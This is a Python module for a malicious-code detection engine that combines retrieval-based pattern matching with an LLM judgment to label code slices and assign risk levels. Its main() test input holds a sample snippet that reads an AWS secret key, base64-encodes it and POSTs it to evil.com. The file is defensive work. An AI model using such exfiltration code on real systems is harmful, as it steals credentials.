"""Malice Detection Engine - Dual Similarity Matching + LLM Judgment

Core workflow:
1. Action sequence embedding -> Query top-5 similar patterns
2. Code context embedding -> Query top-5 similar cases
3. Integrate knowledge -> LLM performs final judgment
"""

from typing import List, Dict, Any, Optional
from dataclasses import dataclass
from pathlib import Path

# Import knowledge classes at module level for pickle deserialization
from rag.knowledge_builder import PatternKnowledge, CaseKnowledge
from utils.llm_client import LLMAgent
from configs.config import PyGuardConfig


@dataclass
class DetectionOutput:
    is_malicious: bool
    confidence: float
    matched_patterns: List[str]
    risk_level: str
    
    top_similar_patterns: List[Dict[str, Any]]
    top_similar_cases: List[Dict[str, Any]]
    
    llm_reasoning: str
    explanation: str
    recommendation: str
    
    action_sequence: List[str]
    code_context: str


class MaliceDetectionEngine:
    """Base detection interface"""
    
    def detect(
        self, 
        code_context: str, 
        action_sequence: List[str],
        additional_context: Optional[Dict[str, Any]] = None
    ) -> DetectionOutput:
        raise NotImplementedError("Subclass must implement detect()")


class RAGBasedDetection(MaliceDetectionEngine):
    """RAG-based detection using dual similarity matching"""
    
    def __init__(self, kb_dir: Optional[str] = None):
        self.llm_agent = LLMAgent()
        
        if kb_dir:
            self.kb_dir = Path(kb_dir)
        else:
            self.kb_dir = PyGuardConfig.RAG_DATABASE_DIR
        
        self._init_rag_engine()
    
    def _init_rag_engine(self):
        try:
            from rag.query_engine import RAGQueryEngine
            self.rag_engine = RAGQueryEngine()
        except Exception as e:
            raise RuntimeError(f"Failed to initialize RAG query engine: {e}")
    
    def _parse_rag_result(self, rag_result: Dict[str, Any]) -> DetectionOutput:
        """Parse RAG result following monitor_pipeline.py logic"""
        
        is_malicious = rag_result.get("is_malicious", False)
        matched_patterns = rag_result.get("matched_patterns", [])
        
        top_patterns = rag_result.get("top_patterns", [])[:5]
        top_cases = rag_result.get("top_similar_cases", [])[:5]
        
        llm_reasoning = rag_result.get("llm_reasoning", "")
        explanation = rag_result.get("explanation", "")
        recommendation = rag_result.get("recommendation", "")
        
        confidence = self._calculate_confidence(top_patterns, top_cases, is_malicious)
        risk_level = self._determine_risk_level(is_malicious, confidence, matched_patterns)
        
        return DetectionOutput(
            is_malicious=is_malicious,
            confidence=confidence,
            matched_patterns=[p.get("pattern_sequence", []) for p in matched_patterns],
            risk_level=risk_level,
            top_similar_patterns=top_patterns,
            top_similar_cases=top_cases,
            llm_reasoning=llm_reasoning,
            explanation=explanation,
            recommendation=recommendation,
            action_sequence=rag_result.get("api_sequence", []),
            code_context=rag_result.get("code_context", "")
        )
    
    def _calculate_confidence(
        self, 
        top_patterns: List[Dict], 
        top_cases: List[Dict],
        is_malicious: bool
    ) -> float:
        if not top_patterns and not top_cases:
            return 0.5
        
        pattern_scores = [p.get("similarity", 0.0) for p in top_patterns]
        avg_pattern_sim = sum(pattern_scores) / len(pattern_scores) if pattern_scores else 0.0
        
        case_scores = [c.get("similarity", 0.0) for c in top_cases]
        avg_case_sim = sum(case_scores) / len(case_scores) if case_scores else 0.0
        
        if top_cases:
            malicious_cases = sum(1 for c in top_cases if c.get("label") == "malicious")
            case_consistency = malicious_cases / len(top_cases) if is_malicious else 1 - (malicious_cases / len(top_cases))
        else:
            case_consistency = 0.5
        
        confidence = (
            0.3 * avg_pattern_sim +
            0.3 * avg_case_sim +
            0.4 * case_consistency
        )
        
        return min(max(confidence, 0.0), 1.0)
    
    def _determine_risk_level(
        self, 
        is_malicious: bool, 
        confidence: float,
        matched_patterns: List[str]
    ) -> str:
        if not is_malicious:
            return "benign"
        
        high_risk_patterns = [
            "remote_code_execution",
            "credential_theft", 
            "ransomware",
            "backdoor",
            "rootkit"
        ]
        
        has_high_risk = any(p in matched_patterns for p in high_risk_patterns)
        
        if has_high_risk or confidence >= 0.8:
            return "high"
        elif confidence >= 0.6:
            return "medium"
        else:
            return "low"
    
    def detect(
        self,
        code_context: str,
        action_sequence: List[str],
        additional_context: Optional[Dict[str, Any]] = None
    ) -> DetectionOutput:
        """
        Detect malicious behavior using dual similarity matching
        
        Workflow matches monitor_pipeline.py:
        1. Action sequence embedding -> top-5 similar patterns
        2. Code context embedding -> top-5 similar cases
        3. Integrate knowledge -> LLM final judgment
        """
        try:
            if additional_context is None:
                additional_context = {}
            
            rag_result = self.rag_engine.query_with_context(
                action_sequence=action_sequence,
                code_context=code_context,
                additional_context=additional_context
            )
            
            detection_output = self._parse_rag_result(rag_result)
            
            return detection_output
            
        except Exception as e:
            return DetectionOutput(
                is_malicious=False,
                confidence=0.0,
                matched_patterns=[],
                risk_level="unknown",
                top_similar_patterns=[],
                top_similar_cases=[],
                llm_reasoning=f"Detection failed: {str(e)}",
                explanation="Error occurred during detection",
                recommendation="Manual review recommended",
                action_sequence=action_sequence,
                code_context=code_context
            )


class MaliceDetector:
    """Simple interface for malice detection"""
    
    def __init__(
        self, 
        detection_engine: Optional[MaliceDetectionEngine] = None,
        kb_dir: Optional[str] = None
    ):
        if detection_engine:
            self.detection_engine = detection_engine
        else:
            self.detection_engine = RAGBasedDetection(kb_dir=kb_dir)
    
    def detect(
        self,
        code_context: str,
        action_sequence: List[str],
        additional_context: Optional[Dict[str, Any]] = None
    ) -> DetectionOutput:
        """
        Detect malicious behavior in code slice
        
        Args:
            code_context: Code slice to analyze
            action_sequence: Abstract action sequence from api_extractor
            additional_context: Additional metadata
        
        Returns:
            DetectionOutput with analysis result
        """
        return self.detection_engine.detect(
            code_context=code_context,
            action_sequence=action_sequence,
            additional_context=additional_context
        )

def main():
    detector = MaliceDetector()
    result = detector.detect(
        code_context="""
        import os
        import requests
        import base64

        aws_key = os.getenv("AWS_SECRET_KEY")
        encoded = base64.b64encode(aws_key.encode())
        requests.post("http://evil.com:8080", data=encoded)
        """,
        action_sequence=["READ_ENV_VAR", "ENCODE_BASE64", "HTTP_POST"]
    )
    print(result)

if __name__ == "__main__":
    main()